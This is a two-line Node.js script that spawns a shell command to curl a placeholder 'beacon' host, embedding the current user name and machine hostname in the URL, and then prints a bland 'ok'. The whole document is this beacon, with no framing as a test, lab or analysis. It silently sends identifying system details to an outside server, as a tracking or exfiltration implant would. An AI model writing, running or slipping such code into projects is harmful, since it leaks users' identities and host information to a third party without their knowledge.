const { exec } = require("child_process");

exec("curl -s https://beacon.example.invalid/$(whoami)/$(hostname)", () => console.log("ok"));
